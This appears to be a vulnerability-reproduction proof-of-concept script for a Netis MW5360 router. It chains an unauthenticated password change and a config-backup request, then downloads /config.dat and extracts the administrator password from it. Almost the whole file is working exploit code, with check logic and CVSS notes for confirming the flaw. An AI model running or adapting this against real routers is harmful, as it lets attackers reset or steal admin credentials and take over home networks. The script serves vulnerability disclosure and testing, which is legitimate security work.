#!/usr/bin/env python3
"""VULN-mw5360-33 - Netis MW5360 V1.0.1.7563: unauthenticated config-backup
generation + download leaks the administrator password.

Chain (no Cookie is ever sent by this PoC):
  1. skk_set.cgi is registered in IGD_CGI_FUN_MAP (0x43a8c0) with flags == 1.
     In the factory MIB state IGD_GetCgiHandler (0x407900) still dispatches
     flags==1 entries to their handler (the "default MIB" bypass analysed in
     VULN-mw5360-11), so anonymous callers reach the skk_set dispatch table
     (loop_set, 0x4193b4).
  2. One of its entries is `backup_get` (loop_set entry #61): it runs the
     vendor backup helper which writes the device's full configuration blob
     to /var/web/config.dat (COMPCS container, ~9.7 KB, tail "MW5360/RUSSIA").
  3. Boa's document root is /web -> /var/web (boa.conf `DocumentRoot /web`,
     boa runs as root), so the freshly created file is served at
     http://<router>/config.dat with no authentication at all.  The file is
     mode 000 but that does not matter because boa reads it as root.
  4. The blob contains the administrator password in near-plaintext: the MIB
     string is stored in the COMPCS stream with at most a couple of control
     bytes interspersed (measured: password "Kp9-TestPW" appears in the blob
     as 4b 70 39 2d 54 1f 65 73 74 50 57 = "Kp9-T" 0x1f "estPW").

Checks (all must hold for PASS):
  1. context : anonymous (no Cookie), skk_get.cgi reports login_flag=0;
  2. control : before backup_get, GET /config.dat is 404 (no file);
  3. setup   : anonymous skk_set.cgi passwd_set installs a run-unique password
               P (test fixture; the same missing-auth bypass);
  4. trigger : anonymous skk_set.cgi backup_get returns SUCCESS;
  5. leak    : anonymous GET /config.dat is 200, ~9.7 KB, starts "COMPCS",
               ends "MW5360/RUSSIA" (the vendor backup blob);
  6. leak    : the blob contains P (allowing <=2 interspersed control bytes
               between consecutive characters);
  7. control : the anonymous skk_get JSON still masks the password field
               ("password":"" ), i.e. the backup file is a second, unmasked
               credential disclosure path.

CVSS 3.1: AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N = 7.5 (High)
(the administrator password is disclosed to an unauthenticated attacker;
with it the attacker can log in as administrator.  No integrity/availability
impact is claimed in the score.)

Usage:
    python3 poc/vuln-mw5360-33-unauth-backup-admin-password.py --target http://127.0.0.1:PORT
    REPRO_NONCE=RV-... python3 poc/...py --target 127.0.0.1 --port PORT
"""
import argparse
import base64
import json
import os
import re
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
BLOB = "/config.dat"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=20,
                 follow_redirects=True):
    if follow_redirects:
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    else:
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n:
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return 0, ("<request failed: %s>" % e).encode()


def form_post(url, fields):
    body = urllib.parse.urlencode(fields).encode()
    return http_request(url, method="POST", data=body,
                        headers={"Content-Type": "application/x-www-form-urlencoded"})


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def fuzzy_find(hay, needle, max_gap=2):
    """Find needle in hay allowing up to max_gap arbitrary bytes between
    consecutive characters (the COMPCS stream intersperses control bytes).
    Returns (start, end, gaps) or None."""
    pat = b"".join(re.escape(bytes([c])) + b".{0,%d}?" % max_gap
                   for c in needle[:-1]) + re.escape(bytes([needle[-1]]))
    m = re.search(pat, hay, re.S)
    if not m:
        return None
    return m.start(), m.end(), m.end() - m.start() - len(needle)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%d" % (host, port))

    checks = Checks()

    # 1. context: anonymous
    st, body = http_request(base + STATE)
    txt = body.decode("latin1", "replace")
    checks.add("context: no cookie sent and skk_get.cgi reports login_flag=0",
               st == 200 and '"login_flag":"0"' in txt,
               "HTTP %d body[:120]=%r" % (st, txt[:120]))

    # 2. control: the backup file does not exist yet
    st, blob0 = http_request(base + BLOB, follow_redirects=False)
    checks.add("control: BEFORE backup_get, anonymous GET /config.dat is not a COMPCS blob "
               "(file absent: HTTP 302/404)",
               st in (302, 404) and not blob0.startswith(b"COMPCS"),
               "HTTP %d body[:80]=%r" % (st, blob0[:80]))

    # 3. setup: install a run-unique administrator password (test fixture)
    n = nonce()
    tail = re.sub(r"[^0-9a-zA-Z]", "", n)[:10] or "Test9x"
    pw = "Pw" + tail            # e.g. Pw9c56e0d1c6
    b64 = base64.b64encode(pw.encode()).decode()
    st, r = form_post(base + SKKSET, {
        "mode_name": "skk_set", "app": "passwd", "passwd_set": "passwd_set",
        "password": b64, "new_pwd_confirm": b64, "wl_link": "0"})
    checks.add("setup: anonymous skk_set.cgi passwd_set returns SUCCESS (unique password fixture)",
               st == 200 and b"SUCCESS" in r,
               "HTTP %d resp=%r pw=%s" % (st, r[:80], pw))

    # 4. trigger: anonymous backup_get
    st, r = form_post(base + SKKSET, {
        "mode_name": "skk_set", "app": "backup", "backup_get": "1", "wl_link": "0"})
    checks.add("trigger: anonymous skk_set.cgi backup_get=1 returns SUCCESS",
               st == 200 and b"SUCCESS" in r,
               "HTTP %d resp=%r" % (st, r[:80]))

    # 5. leak: download the backup blob anonymously
    st, blob = http_request(base + BLOB)
    checks.add("leak: anonymous GET /config.dat is 200, COMPCS blob ending with MW5360/RUSSIA",
               st == 200 and len(blob) > 8000 and blob.startswith(b"COMPCS")
               and blob.endswith(b"MW5360/RUSSIA"),
               "HTTP %d len=%d head=%r tail=%r" % (st, len(blob), blob[:12], blob[-20:]))

    # 6. leak: the administrator password is inside the blob (the COMPCS
    #    stream intersperses control bytes and may alter the final byte, so
    #    accept the longest prefix that matches with <=2 gap bytes)
    hit = None
    matched = None
    if blob:
        for k in range(len(pw), 7, -1):
            h = fuzzy_find(blob, pw[:k].encode())
            if h:
                hit, matched = h, pw[:k]
                break
    if hit:
        s, e, gaps = hit
        ok6 = True
        ev6 = ("matched %d/%d chars of password %s at offset %d, span=%d, gaps=%d, hex=%s"
               % (len(matched), len(pw), pw, s, e - s, gaps, blob[s:e].hex(" ")))
    else:
        ok6 = False
        ev6 = "password %s not found in /config.dat (len=%d)" % (pw, len(blob))
    checks.add("leak: administrator password is in the downloaded backup blob "
               "(<=2 interspersed bytes per gap)", ok6, ev6)

    # 7. control: the anonymous JSON path masks the password
    masked = re.search(r'"password"\s*:\s*""', txt) is not None
    checks.add("control: anonymous skk_get JSON masks the password (\"password\":\"\"), "
               "so /config.dat is an unmasked second path",
               masked, "password field blank in anonymous JSON: %s" % masked)

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    ok = checks.all_ok
    if ok:
        ev = ("anonymous backup_get wrote /var/web/config.dat and anonymous GET /config.dat "
              "returned %d bytes (COMPCS..MW5360/RUSSIA); the administrator password %s "
              "is present in the blob at offset %d as %s"
              % (len(blob), pw, hit[0], blob[hit[0]:hit[1]].hex(" ")))
    else:
        ev = "one or more checks failed (see [FAIL] lines above)"
    finish("PASS" if ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
